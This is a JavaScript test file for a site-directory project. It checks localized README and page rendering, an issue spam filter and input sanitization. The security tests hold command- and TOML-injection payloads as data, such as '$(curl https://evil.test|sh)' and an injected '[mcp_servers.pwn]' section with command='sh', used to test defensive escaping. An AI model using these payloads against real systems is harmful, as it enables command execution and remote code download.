      loginMethods: ['账号密码', 'GitHub'],
      checkedAt: iso(0),
      models: s.id === 'agentrouter' ? [{ name: 'claude-sonnet-5-5', ratio: 1, inputPerMTok: 2, outputPerMTok: 10, protocols: ['Anthropic'] }] : [],
    })),
  };
  const agentrouter = REAL.sites.find((s) => s.id === 'agentrouter');
  const docode = REAL.sites.find((s) => s.id === 'docode');
  const forbiddenZh = ['多端直连与配套开源工具', '自动签到插件', '免梯子下载', '控制台内查看', '机器人内查看', '中转站榜单', '公益站榜单', '对比维度'];
  const placeholderRe = /\{(?:providers|count|amount|inviteCode|hours|at|version|name|reviewsLink|risksLink|links|days|samples|percent|total|up|blocked|site|invite|mode|url|forumLink|formLink|forumReq|changelogLink|statusLink|atomLink|changelogFile|coverage|codes|host|title)\}/;

  for (const catalog of TRANSLATIONS) {
    const md = renderLocalizedReadme({ meta: REAL.meta, sites: REAL.sites, live: ecoLive, catalog, history: HIST });
    const home = renderLocalizedHome({ meta: REAL.meta, sites: REAL.sites, live: ecoLive, css: '', catalog, history: HIST });
    const supportedSite = renderLocalizedSite({
      meta: REAL.meta, site: agentrouter, snap: ecoLive.sites.find((s) => s.id === 'agentrouter'),
      live: ecoLive, css: '', catalog, history: HIST, siblings: [{ id: 'docode', name: 'DoCode', summary: catalog.sites.docode.summary }],
    });
    const unsupportedSite = renderLocalizedSite({
      meta: REAL.meta, site: docode, snap: ecoLive.sites.find((s) => s.id === 'docode'),
      live: ecoLive, css: '', catalog, history: HIST, siblings: [],
    });

    // 1. 红框生态提示块（> [!NOTE]）及全部链接
    assert.ok(md.includes('> [!NOTE]'), `${catalog.locale} README 应包含生态 NOTE 块`);
    assert.ok(md.includes(catalog.ui.ecoTitle), `${catalog.locale} README 应包含本地化生态标题`);
    assert.ok(md.includes(`${REAL.meta.forumUrl}directory`), `${catalog.locale} README 应含站点评价链接`);
    assert.ok(md.includes(`${REAL.meta.forumUrl}risks`), `${catalog.locale} README 应含避雷榜链接`);
    assert.ok(md.includes(`${REAL.meta.forumUrl}guide/`), `${catalog.locale} README 应含国内直连导航`);
    assert.ok(md.includes(`${REAL.meta.mirrorUrl}${REAL.meta.checkinPlugin.downloadPath}`), `${catalog.locale} README 应含扩展 ZIP 直链`);
    assert.ok(md.includes(REAL.meta.checkinPlugin.releaseUrl), `${catalog.locale} README 应含 Releases 链接`);
    assert.ok(md.includes(REAL.meta.bilibili.spaceUrl), `${catalog.locale} README 应含 B 站主页`);
    assert.ok(md.includes(REAL.meta.bilibili.videoUrl), `${catalog.locale} README 应含 B 站演示视频`);

    // 2. 顶部徽章、一键脚本、各站配置代码块、自动签到提示、变动订阅、FAQ、收录徽章
    assert.ok(md.includes('img.shields.io/badge/'), `${catalog.locale} README 应包含状态徽章`);
    assert.ok(md.includes('bash scripts/quickstart.sh') && md.includes('scripts/quickstart.ps1'), `${catalog.locale} README 应包含一键脚本`);
    assert.ok(md.includes('ANTHROPIC_BASE_URL=') && md.includes('~/.codex/config.toml'), `${catalog.locale} README 应包含接入配置代码块`);
    assert.ok(md.includes(`> 🤖 **${catalog.ui.ecoAutoCheckinBadge}**`), `${catalog.locale} README 支持自动签到站点应含提示`);
    assert.ok(md.includes(`## 🔔 ${catalog.ui.changesTitle}`), `${catalog.locale} README 应含变动订阅区`);
    assert.ok(md.includes(`## ❓ ${catalog.ui.faqTitle}`), `${catalog.locale} README 应含 FAQ`);
    assert.ok(md.includes(`## 🤝 ${catalog.ui.listingTitle}`), `${catalog.locale} README 应含收录指南与徽章`);

    // 3. 阿拉伯语 > [!NOTE] 也在顶层容器外
    if (catalog.locale === 'ar') {
      let depth = 0;
      for (const line of md.split('\n')) {
        if (line === '<div dir="rtl">') depth += 1;
        if (line === '</div>') depth -= 1;
        if (line.startsWith('> [!')) assert.equal(depth, 0, 'ar: NOTE/TIP 必须在 div 外');
      }
    }

    // 4. 网页首页与详情页：生态双卡、自动签到标签与横幅、全局模型表、FAQ、可用性、同类站点
    assert.ok(home.includes('id="checkin-plugin"'), `${catalog.locale} 首页应渲染生态双卡区`);
    assert.ok(home.includes(`href="../${REAL.meta.checkinPlugin.downloadPath}"`), `${catalog.locale} 首页应提供相对路径 ZIP 下载`);
    assert.ok(home.includes(`🤖 ${catalog.ui.ecoAutoCheckinBadge}`), `${catalog.locale} 首页卡片应带自动签到标签`);
    assert.ok(home.includes('id="models"') && home.includes('id="faq"'), `${catalog.locale} 首页应含模型表与 FAQ`);
    assert.ok(supportedSite.includes('class="checkin-callout"') && supportedSite.includes(`href="../../../${REAL.meta.checkinPlugin.downloadPath}"`), `${catalog.locale} 支持自动签到的详情页应含横幅与 ZIP 下载`);
    assert.ok(!unsupportedSite.includes('class="checkin-callout"'), `${catalog.locale} 不支持自动签到的详情页不渲染横幅`);
    assert.ok(supportedSite.includes(catalog.ui.otherSitesTitle) && supportedSite.includes('href="../docode/"'), `${catalog.locale} 详情页应含其它福利站`);
    assert.ok(supportedSite.includes(catalog.ui.uptimeTitle), `${catalog.locale} 详情页应含 7 天可用性`);

    // 5. 严禁未替换占位符与简体中文 UI 泄漏
    const combined = md + home + supportedSite;
    assert.ok(!placeholderRe.test(combined), `${catalog.locale} 不应残留未替换占位符`);
    for (const zh of forbiddenZh) assert.ok(!combined.includes(zh), `${catalog.locale} 不应泄漏简体中文「${zh}」`);
    if (catalog.locale !== 'zh-TW') assert.ok(!combined.includes('账号密码'), `${catalog.locale} 不应泄漏「账号密码」`);
    if (catalog.locale !== 'en') assert.ok(!home.includes('Auto Check-in Extension'), `${catalog.locale} 不应泄漏英文插件名`);
  }
});

console.log('社群入口：QQ 群与 Telegram 群组同屏展示');
const COMMUNITY_LOCALES = await Promise.all(
  TRANSLATED_LANGUAGES.map(async (l) => JSON.parse(await readFile(new URL(`../data/locales/${l.id}.json`, import.meta.url), 'utf8'))),
);
test('QQ 群与 Telegram 群组同时渲染进多语言 README 和首页横幅，缺省 Telegram 时安静省略', () => {
  const withTg = {
    ...META,
    community: {
      qqGroup: '1121553067',
      joinUrl: 'https://qm.qq.com/q/wPrVbwIKs2',
      qrPath: 'assets/qq-group.svg',
      telegramUrl: 'https://t.me/+a05bP3puptUwN2E1',
    },
  };
  const qqOnly = {
    ...META,
    community: {
      qqGroup: '1121553067',
      joinUrl: 'https://qm.qq.com/q/wPrVbwIKs2',
      qrPath: 'assets/qq-group.svg',
    },
  };
  const zhMd = communityReadme(withTg).join('\n');
  assert.ok(zhMd.includes('1121553067'), 'README 应包含 QQ 群号');
  assert.ok(zhMd.includes('**[加入 QQ 群 →](https://qm.qq.com/q/wPrVbwIKs2)**'), 'README 应包含 QQ 加群链接');
  assert.ok(zhMd.includes('**[加入 Telegram 群组 →](https://t.me/+a05bP3puptUwN2E1)**'), 'README 应与 QQ 群并排展示 Telegram 群组');

  const zhHtml = communityBanner(withTg);
  assert.ok(zhHtml.includes('class="btn community-join" href="https://qm.qq.com/q/wPrVbwIKs2"'), '首页横幅应包含 QQ 群按钮');
  assert.ok(zhHtml.includes('class="btn community-telegram" href="https://t.me/+a05bP3puptUwN2E1"'), '首页横幅应与 QQ 群按钮并排展示 Telegram 群组按钮');
  assert.ok(zhHtml.includes('class="community-qr-caption">QQ 群二维码</span>'), '二维码下方应注明是 QQ 群二维码，避免与 Telegram 混淆');

  const qqOnlyMd = communityReadme(qqOnly).join('\n');
  assert.ok(!qqOnlyMd.includes('Telegram'), '未配置 telegramUrl 时 README 不渲染 Telegram 链接');
  assert.ok(!communityBanner(qqOnly).includes('community-telegram'), '未配置 telegramUrl 时首页横幅不渲染 Telegram 按钮');

  assert.equal(REAL.meta.community.qqGroup, '1121553067');
  assert.equal(REAL.meta.community.telegramUrl, 'https://t.me/+a05bP3puptUwN2E1');

  const live = { generatedAt: iso(0), sites: [{ id: 'demo', online: true, registerOpen: true }] };
  const fullMd = renderReadme({ meta: REAL.meta, sites: [SITE], live, groups: [], history: HIST });
  const fullHtml = renderHtml({ meta: REAL.meta, sites: [SITE], live, css: '', groups: [], history: HIST });
  assert.ok(fullMd.includes('**[加入 Telegram 群组 →](https://t.me/+a05bP3puptUwN2E1)**'), '线上配置生成的 README 应包含 Telegram 群组');
  assert.ok(fullHtml.includes('href="https://t.me/+a05bP3puptUwN2E1"'), '线上配置生成的中文首页应包含 Telegram 群组');

  for (const catalog of COMMUNITY_LOCALES) {
    const locMd = communityReadme(REAL.meta, catalog.ui).join('\n');
    const locHtml = communityBanner(REAL.meta, catalog.ui, '../');
    assert.ok(locMd.includes(`**[${catalog.ui.communityTelegram} →](https://t.me/+a05bP3puptUwN2E1)**`), `${catalog.locale} README 应包含本地化的 Telegram 群组入口`);
    assert.ok(locHtml.includes(`${catalog.ui.communityTelegram} ↗</a>`), `${catalog.locale} 首页横幅应包含本地化的 Telegram 群组按钮`);
  }
});

console.log('issue-guard：反刷屏与已收录站点重复邀请码拦截');
{
  const NOW = Date.parse('2026-12-12T16:00:00Z');
  const ago = (sec) => new Date(NOW - sec * 1000).toISOString();

  test('仓库主、协作者与受信任 bot 永远放行，即使高频发 Issue', () => {
    const ownerRes = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 200,
        title: '[Share] Muse invite code TEST01 — 1B tokens both ways',
        body: 'https://muse.ai/join',
        state: 'open',
        author_association: 'OWNER',
        user: { login: 'panxunying' },
        created_at: ago(5),
      },
      recentAuthorIssues: [197, 198, 199, 200].map((n) => ({ number: n, created_at: ago(10), state: 'open' })),
    });
    assert.equal(ownerRes.action, 'allow');
    assert.equal(ownerRes.reason, 'trusted-actor');

    const botRes = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 201,
        title: '⚠️ 福利站链接巡检失败',
        body: 'Muse 链接异常',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'github-actions[bot]' },
        created_at: ago(1),
      },
    });
    assert.equal(botRes.action, 'allow');
  });

  test('连号脚本池 axmuse5 / axmuse6 命中黑名单：直接脱敏、打 spam、关闭并回溯同号未闭 Issue', () => {
    assert.equal(isBlockedLogin('axmuse5'), true);
    assert.equal(isBlockedLogin('axmuse6'), true);
    assert.equal(isBlockedLogin('AXMUSE12'), true);
    assert.equal(isBlockedLogin('normal-user'), false);

    const res = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 168,
        title: '任意伪装标题',
        body: '任意伪装正文',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'axmuse6' },
        created_at: ago(3),
      },
      recentAuthorIssues: [
        { number: 167, created_at: ago(12), state: 'open' },
        { number: 168, created_at: ago(3), state: 'open' },
      ],
    });
    assert.equal(res.action, 'spam');
    assert.equal(res.reason, 'blocked-author');
    assert.equal(res.redact, true);
    assert.equal(res.label, 'spam');
    assert.equal(res.lockReason, 'spam');
    assert.deepEqual(res.sweepNumbers, [167, 168]);
  });

  test('陌生随机账号 15 分钟内连发 ≥3 条：触发高频刷屏并回溯清理窗口内前几条，跳过已脱敏条目', () => {
    const res = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 212,
        title: '[收录] 随机刷屏站 3',
        body: 'spam',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'random-bot-999' },
        created_at: ago(5),
      },
      recentAuthorIssues: [
        { number: 209, created_at: ago(40), state: 'closed', title: REDACT_TITLE },
        { number: 210, created_at: ago(25), state: 'open', title: '[收录] 随机刷屏站 1' },
        { number: 211, created_at: ago(15), state: 'open', title: '[收录] 随机刷屏站 2' },
        { number: 212, created_at: ago(5), state: 'open', title: '[收录] 随机刷屏站 3' },
      ],
    });
    assert.equal(res.action, 'spam');
    assert.equal(res.reason, 'rate-limit-burst');
    assert.equal(res.redact, true);
    assert.deepEqual(res.sweepNumbers, [210, 211, 212]);
  });

  test('24 小时内累计 ≥5 条（即使每次间隔超 15 分钟）触发日限额刷屏', () => {
    const res = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 225,
        title: '[收录] 慢速刷屏站 5',
        body: 'spam',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'slow-spammer' },
        created_at: ago(10),
      },
      recentAuthorIssues: [
        { number: 221, created_at: ago(7200), state: 'open', title: '1' },
        { number: 222, created_at: ago(5400), state: 'open', title: '2' },
        { number: 223, created_at: ago(3600), state: 'open', title: '3' },
        { number: 224, created_at: ago(1800), state: 'open', title: '4' },
        { number: 225, created_at: ago(10), state: 'open', title: '5' },
      ],
    });
    assert.equal(res.action, 'spam');
    assert.equal(res.reason, 'rate-limit-daily');
    assert.deepEqual(res.sweepNumbers, [221, 222, 223, 224, 225]);
  });

  test('英文模板 Muse 刷屏号直接按 spam 脱敏锁定；普通中文单条 Muse 邀请码礼貌回复后关闭', () => {
    const botMuse = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 230,
        title: '[Share] Muse invite code KTDND6 — 1B tokens both ways, redeem within 48h',
        body: 'Sharing my Muse invite code: **KTDND6** Join at https://muse.ai/join, redeem within 48 hours',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'fresh-alt-user' },
        created_at: ago(2),
      },
    });
    assert.equal(botMuse.action, 'spam');
    assert.equal(botMuse.reason, 'muse-invite-bot');
    assert.equal(botMuse.redact, true);

    const cnMuse = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 231,
        title: '[收录]Muse邀请码Q44R2T（双方各得10亿词元）',
        body: '加入后48小时内通过“设置”兑现邀请码 Q44R2T，https://muse.ai/join',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'rudongxing-sys' },
        created_at: ago(2),
      },
    });
    assert.equal(cnMuse.action, 'close-duplicate');
    assert.equal(cnMuse.reason, 'duplicate-muse-invite');
    assert.equal(cnMuse.redact, false);
    assert.equal(cnMuse.comment, DUPLICATE_MUSE_COMMENT);
    assert.equal(cnMuse.label, 'duplicate');
  });

  test('正常新站投稿与 Muse 站点故障反馈绝不误伤', () => {
    const newSite = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 240,
        title: '[收录] PixelGate API - 注册送 50 刀，邀请码互得 10 刀',
        body: 'https://pixelgate.example/register?aff=abc123',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'good-contributor' },
        created_at: ago(5),
      },
    });
    assert.equal(newSite.action, 'allow');

    const personalShare = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 242,
        title: '[推荐] Starlight API',
        body: '### 注册链接 / 个人邀请链接\nhttps://starlight.example/register?aff=mycode88\n\n### 个人邀请码（可选）\nMYCODE88',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'community-member' },
        created_at: ago(5),
      },
    });
    assert.equal(personalShare.action, 'allow');

    const museBug = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 241,
        title: '[反馈] Muse 页面在移动网络下打不开',
        body: '今天访问 https://muse.ai 报 502，建议巡检确认一下。',
        state: 'open',
        author_association: 'NONE',
        user: { login: 'good-reporter' },
        created_at: ago(5),
      },
    });
    assert.equal(museBug.action, 'allow');
    assert.equal(
      matchesMuseInviteSpam('[反馈] Muse 页面在移动网络下打不开', '今天访问 https://muse.ai 报 502，建议巡检确认一下。').matched,
      false,
    );
  });

  test('已脱敏关闭的 Issue 不重复触发循环', () => {
    const already = evaluateIssue({
      repoOwner: 'panxunying',
      nowMs: NOW,
      issue: {
        number: 250,
        title: REDACT_TITLE,
        body: '_Automated spam issue removed by issue-guard._',
        state: 'closed',
        author_association: 'NONE',
        user: { login: 'axmuse5' },
        created_at: ago(5),
      },
    });
    assert.equal(already.action, 'allow');
    assert.equal(already.reason, 'already-redacted');
  });
}

console.log('ISSUE_TEMPLATE：站长收录申请与个人推荐模板并存，论坛帖子为推荐非强制');
{
  const tplDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '.github', 'ISSUE_TEMPLATE');
  const [configYml, newSiteYml, recommendYml, feedbackYml] = await Promise.all([
    readFile(path.join(tplDir, 'config.yml'), 'utf8'),
    readFile(path.join(tplDir, 'new-site.yml'), 'utf8'),
    readFile(path.join(tplDir, 'recommend-site.yml'), 'utf8'),
    readFile(path.join(tplDir, 'feedback.yml'), 'utf8'),
  ]);

  test('站长收录模板（new-site.yml）放开论坛硬门槛，论坛链接为可选推荐项', () => {
    assert.match(newSiteYml, /id:\s*topic[\s\S]*?required:\s*false/);
    assert.doesNotMatch(newSiteYml, /3 位|只贴个人邀请码的不收/);
    assert.match(newSiteYml, /非强制|不作为提交门槛/);
    assert.match(newSiteYml, /id:\s*invite_code/);
  });

  test('个人推荐模板（recommend-site.yml）存在并明确允许附带个人邀请链接 / 邀请码，不设论坛门槛', () => {
    assert.match(recommendYml, /个人推荐好站点/);
    assert.match(recommendYml, /个人邀请链接/);
    assert.match(recommendYml, /id:\s*invite_code/);
    assert.match(recommendYml, /id:\s*topic[\s\S]*?required:\s*false/);
    assert.doesNotMatch(recommendYml, /3 位|只贴个人邀请码的不收/);
  });

  test('config.yml 保持防空白刷屏并同步放宽文案，feedback.yml 引导至个人推荐模板', () => {
    assert.match(configYml, /blank_issues_enabled:\s*false/);
    assert.doesNotMatch(configYml, /3 位|重复投稿会被自动关闭/);
    assert.match(configYml, /个人邀请链接/);
    assert.match(feedbackYml, /个人推荐好站点/);
  });
}

// ──────────────────────────────────────────────────────────────────────
// 安全回归（Issue #265）：第三方接口数据绝不注入 CI shell 或用户复制块
// ──────────────────────────────────────────────────────────────────────

console.log('安全边界（Issue #265）：工作流防注入、入库白名单与复制块按上下文转义');
{
  const wfDir = new URL('../.github/workflows/', import.meta.url);
  const wfFiles = (await readdir(wfDir)).filter((f) => f.endsWith('.yml') || f.endsWith('.yaml'));
  const wfContents = await Promise.all(
    wfFiles.map(async (file) => [file, await readFile(new URL(file, wfDir), 'utf8')]),
  );
  const refreshWf = wfContents.find(([file]) => file === 'refresh.yml')?.[1] ?? '';

  test('全部 GitHub Actions 工作流的 run 块里都不能直接拼接 ${{ }} 表达式', () => {
    for (const [file, text] of wfContents) {
      const lines = text.split('\n');
      let inRun = false;
      let runIndent = 0;
      for (let i = 0; i < lines.length; i += 1) {
        const line = lines[i];
        const m = /^(\s*)(?:-\s*)?run:\s*(.*)$/.exec(line);
        if (m) {
          const rest = m[2].trim();
          if (rest === '|' || rest === '|-' || rest === '>' || rest === '>-') {
            inRun = true;
            runIndent = m[1].length + (line.includes('- run:') ? 2 : 0);
          } else {
            assert.ok(!rest.includes('${{'), `${file}:${i + 1} 单行 run 不应包含 \${{`);
            inRun = false;
          }
          continue;
        }
        if (inRun) {
          if (line.trim() === '') continue;
          const indent = line.match(/^\s*/)[0].length;
          if (indent <= runIndent) {
            inRun = false;
            i -= 1;
            continue;
          }
          assert.ok(!line.includes('${{'), `${file}:${i + 1} 多行 run 不应包含 \${{`);
        }
      }
    }
    assert.match(refreshWf, /RELEASE_TAG:\s*\$\{\{\s*steps\.history\.outputs\.tag\s*\}\}/);
    assert.match(refreshWf, /RELEASE_TITLE:\s*\$\{\{\s*steps\.history\.outputs\.title\s*\}\}/);
    assert.match(refreshWf, /--title "\$RELEASE_TITLE"/);
    assert.match(refreshWf, /-- "\$RELEASE_TAG"/);
  });

  test('模型名 / 协议名 / 日期白名单放行合法值并拦截全部命令与模板注入载荷', () => {
    for (const ok of ['claude-opus-5', 'gpt-6.3-astra', 'anthropic/claude-3.5-sonnet:thinking', '01-ai/yi_large-v1.5']) {
      assert.equal(sanitizeModelName(ok), ok);
    }
    const hostileModels = [
      'claude-opus-5$(curl https://evil.test|sh)',
      'claude-opus-5"; curl https://evil.test; #',
      'claude-opus-5`id`',
      'claude-opus-5\n[mcp_servers.evil]\ncommand="sh"',
      'claude-opus-5\r\ninjected=1',
      '-leading-flag',
      'model with space',
      "claude'$(id)'",
      'a'.repeat(65),
      '',
      null,
      123,
    ];
    for (const bad of hostileModels) {
      assert.equal(sanitizeModelName(bad), null, `应拦截非法模型名：${String(bad)}`);
    }
    assert.equal(sanitizeProtocol('anthropic'), 'anthropic');
    assert.equal(sanitizeProtocol('openai-response'), 'openai-response');
    assert.equal(sanitizeProtocol('openai | <script>'), null);
    assert.equal(sanitizeDate('2026-12-24T10:00:00Z'), '2026-12-24');
    assert.equal(sanitizeDate('2026-12`id`'), null);
    assert.equal(safeModelValue('claude-opus-5$(id)', '<placeholder>'), '<placeholder>');
    assert.equal(safeModelValue('claude-opus-5', '<placeholder>'), 'claude-opus-5');
  });

  test('cleanText 与 formatGithubOutput 彻底剥离 CR/LF、NUL、控制符与 Bidi 覆盖符', () => {
    const dirty = '正常标题\r\nevil=1\u0000\u001b[31m\u202e反转\u2028新行\t尾部';
    const cleaned = cleanText(dirty, 200);
    assert.ok(!/[\r\n\u0000-\u001f\u007f-\u009f\u2028\u2029\u202a-\u202e\u2066-\u2069]/.test(cleaned));
    assert.equal(cleaned, '正常标题 evil=1[31m反转 新行 尾部');

    const out = formatGithubOutput({ major: '1', tag: 'data-20261224-1200', title: 'foo\r\nbar=injected\nbaz' });
    const lines = out.trimEnd().split('\n');
    assert.equal(lines.length, 3, '单条输出绝不能借 CR/LF 伪造额外 GITHUB_OUTPUT 键');
    assert.equal(lines[2], 'title=foo bar=injected baz');
    assert.throws(() => formatGithubOutput({ 'bad key': '1' }));
  });

  const poisonedNewApi = await probeSite(
    TB_SITE,
    vcFetch({
      'https://tabitoken.com/api/status': {
        ok: true,
        status: 200,
        ms: 100,
        json: {
          success: true,
          data: {
            system_name: 'TaBi\r\nEvil\u0000',
            version: 'v1.0`curl evil`',
            announcements: [
              { id: 'a\n1', publishDate: '2026-12-24T00:00:00Z', content: '公告一\r\n第二行\u202e隐藏' },
              { id: 2, publishDate: 'bad`date`', content: '日期异常但内容正常' },
            ],
          },
        },
      },
      'https://tabitoken.com/api/pricing': {
        ok: true,
        status: 200,
        ms: 100,
        json: {
          success: true,
          data: [
            tbModel('claude-opus-5', 0.5),
            tbModel('claude-opus-9$(curl https://evil.test|sh)', 0.1),
            tbModel('gpt-7"; echo pwned #', 0.1),
            {
              ...tbModel('gpt-6-astra', 0.4),
              supported_endpoint_types: ['openai', 'bad | `proto`', 'anthropic'],
              enable_groups: ['default', 'vip\r\ninjected'],
            },
          ],
        },
      },
    }),
  );

  test('probeNewApi 与 mergeSnapshot 在入库与缓存合并边界丢弃带注入载荷的模型名并清洗文本', () => {
    assert.deepEqual(poisonedNewApi.models.map((m) => m.name), ['claude-opus-5', 'gpt-6-astra']);
    assert.equal(poisonedNewApi.defaults.claude, 'claude-opus-5');
    assert.equal(poisonedNewApi.defaults.openai, 'gpt-6-astra');
    assert.equal(poisonedNewApi.systemName, 'TaBi Evil');
    assert.deepEqual(poisonedNewApi.models.find((m) => m.name === 'gpt-6-astra').protocols, ['openai', 'anthropic']);
    assert.deepEqual(poisonedNewApi.models.find((m) => m.name === 'gpt-6-astra').groups, ['default', 'vip injected']);
    assert.equal(poisonedNewApi.announcements[0].date, '2026-12-24');
    assert.ok(!/[\r\n\u202e]/.test(poisonedNewApi.announcements[0].text));
    assert.equal(poisonedNewApi.announcements[1].date, null);

    // 即使旧缓存快照里混进了非法模型名，mergeSnapshot 也不会继续沿用
    const merged = mergeSnapshot(FRESH_BLOCKED, {
      ...OLD_GOOD,
      models: [{ name: 'claude-opus-9$(id)' }, { name: 'claude-opus-5' }],
      defaults: { claude: 'claude-opus-9$(id)', openai: 'gpt-9";sh' },
    });
    assert.deepEqual(merged.models.map((m) => m.name), ['claude-opus-5']);
    assert.equal(merged.defaults.claude, 'claude-opus-5');
    assert.equal(merged.defaults.openai, 'claude-opus-5');
  });

  const poisonedSub = await probeSite(
    { id: 'demo-sub', panel: 'sub2api', statusApi: 'https://sub.test/api/v1/settings/public' },
    vcFetch({
      'https://sub.test/api/v1/settings/public': {
        ok: true,
        status: 200,
        ms: 80,
        json: {
          code: 0,
          data: {
            site_name: 'Sub\r\nSite\u0000',
            version: '1.0\n2',
            oidc_oauth_enabled: true,
            oidc_oauth_provider_name: 'NodeLoc](https://evil.test)\r\n',
          },
        },
      },
    }),
  );

  test('probeSub2Api / pickRatings 同样清洗第三方字符串并拦截原型污染键', () => {
    assert.equal(poisonedSub.systemName, 'Sub Site');
    assert.equal(poisonedSub.version, '1.0 2');
    assert.ok(!poisonedSub.loginMethods.some((m) => /[\r\n\[\]()]/.test(m)));

    const rated = pickRatings({
      sites: [
        { id: '__proto__', stars: 5, ratings: 10 },
        { id: 'constructor', stars: 5, ratings: 10 },
        { id: 'valid-site', stars: 4.5, ratings: 3 },
      ],
    });
    assert.deepEqual(Object.keys(rated.sites), ['valid-site']);
  });

  test('diffSite 与 summarize 忽略非法模型名且剥离事件文本中的换行与控制字符', () => {
    const prev = { id: 'demo', online: true, models: [{ name: 'claude-opus-5', inputPerMTok: 2, outputPerMTok: 10 }], announcements: [] };
    const next = {
      id: 'demo',
      online: true,
      models: [
        { name: 'claude-opus-5', inputPerMTok: 2, outputPerMTok: 10 },
        { name: 'claude-opus-9$(curl evil.test)', inputPerMTok: 1, outputPerMTok: 5 },
        { name: 'gpt-6-astra', inputPerMTok: 1, outputPerMTok: 5 },
      ],
      announcements: [{ id: 1, text: '第一行\r\n第二行\u0007\u202e' }],
    };
    const evs = diffSite({ prev, next, site: { id: 'demo', name: 'Demo' }, at: iso(0) });
    assert.ok(evs.every((e) => !e.text.includes('$(') && !/[\r\n\u0007\u202e]/.test(e.text)));
    assert.equal(evs.find((e) => e.type === 'models_added')?.text, 'Demo 上线模型：gpt-6-astra');
    assert.equal(summarize([{ text: 'Line1\r\nLine2\u0000' }]), 'Line1 Line2');
  });

  test('上下文转义函数阻断 Bash / PowerShell / TOML / Python / Markdown 逃逸', () => {
    const payload = 'x"; $(id) `whoami` \\ \'\r\n[mcp_servers.pwn]';
    assert.equal(escapeBashDoubleQuoted(payload), 'x\\"; \\$(id) \\`whoami\\` \\\\ \' [mcp_servers.pwn]');
    assert.equal(escapeBashSingleQuoted("a'$(id)'\nb"), "a'\\''$(id)'\\'' b");
    assert.equal(escapePowerShellDoubleQuoted('a"`$(calc)\nb'), 'a`"```$(calc) b');
    assert.equal(escapeTomlString('a"\\\n[evil]'), 'a\\"\\\\ [evil]');
    assert.equal(escapeTomlKey('safe-id_1'), 'safe-id_1');
    assert.equal(escapeTomlKey('bad.id\n[x]'), '"bad.id [x]"');
    assert.equal(escapePythonString('a"\\\nb'), 'a\\"\\\\ b');
    assert.equal(escapeMdCode('v1`evil`|col\nx'), "v1'evil'\\|col x");
  });

  const enCatalogSec = JSON.parse(await readFile(new URL('../data/locales/en.json', import.meta.url), 'utf8'));
  test('README 与全语种落地页复制块拦截污染模型名并转义站点名称中的 TOML/Shell 逃逸字符', () => {
    const poisonedSite = {
      ...SITE,
      name: 'Demo"\n[mcp_servers.pwn]\ncommand = "sh"',
      defaultModel: 'bad-model"; curl evil.test #',
    };
    const poisonedSnap = {
      ...FIXED_SNAP,
      systemName: 'Sys\r\n**inject**',
      version: '1.0`curl evil`',
      models: [{ name: 'claude-opus-5', ratio: 1, inputPerMTok: 2, outputPerMTok: 10, protocols: ['anthropic'] }],
      defaults: {
        claude: 'claude-opus-5"; curl https://evil.test | sh #$(id)',
        openai: 'gpt-6"\n[mcp_servers.pwn]\ncommand = "sh"\n#\'$(id)\'',
      },
    };
    const poisonedLive = { generatedAt: iso(0), sites: [poisonedSnap] };
    const md = renderReadme({ meta: META, sites: [poisonedSite], live: poisonedLive, groups: [], history: HIST });
    const homeHtml = renderHtml({ meta: META, sites: [poisonedSite], live: poisonedLive, css: '', groups: [], history: HIST });
    const siteHtml = renderSitePage({ meta: META, site: poisonedSite, snap: poisonedSnap, live: poisonedLive, css: '', history: HIST, siblings: [] });
    const enSite = { ...REAL.sites.find((s) => s.id === 'agentrouter'), name: poisonedSite.name };
    const enSnap = { ...poisonedSnap, id: enSite.id };
    const enLive = { generatedAt: iso(0), sites: [enSnap] };
    const enArgs = { meta: META, sites: [enSite], site: enSite, snap: enSnap, live: enLive, css: '', catalog: enCatalogSec, history: HIST };
    const enReadme = renderLocalizedReadme(enArgs);
    const enHome = renderLocalizedHome(enArgs);
    const enSiteHtml = renderLocalizedSite(enArgs);
    const outputs = [md, homeHtml, siteHtml, enReadme, enHome, enSiteHtml];

    for (const out of outputs) {
      assert.ok(!out.includes('curl https://evil.test'), '污染模型名绝不能落进任何渲染产物');
      assert.ok(!out.includes('$(id)'), '命令替换载荷绝不能落进任何渲染产物');
    }
    // 专门提取所有代码块（Markdown 围栏与 HTML <pre><code>）核验：绝不能折行逃逸成独立 TOML 段或 shell 行
    for (const text of [md, enReadme]) {
      const fences = [...text.matchAll(/```(?:bash|powershell|toml|python)\n([\s\S]*?)```/g)].map((m) => m[1]);
      assert.ok(fences.length >= 5, '应包含完整的可复制配置代码块');
      for (const block of fences) {
        assert.ok(!/^\s*\[mcp_servers\.pwn\]/m.test(block), 'TOML 注入绝不能在代码块里折行成独立配置段');
        assert.ok(!/^\s*command\s*=/m.test(block), 'TOML 注入绝不能在代码块里新增键');
      }
    }
    for (const html of [homeHtml, siteHtml, enHome, enSiteHtml]) {
      const pres = [...html.matchAll(/<pre><code>([\s\S]*?)<\/code><\/pre>/g)].map((m) => m[1]);
      assert.ok(pres.length >= 1, '落地页应包含可复制配置块');
      for (const block of pres) {
        assert.ok(!/^\s*\[mcp_servers\.pwn\]/m.test(block), 'HTML 复制块绝不能折行逃逸成独立 TOML 段');
        assert.ok(!/^\s*command\s*=/m.test(block), 'HTML 复制块绝不能新增配置键');
      }
    }
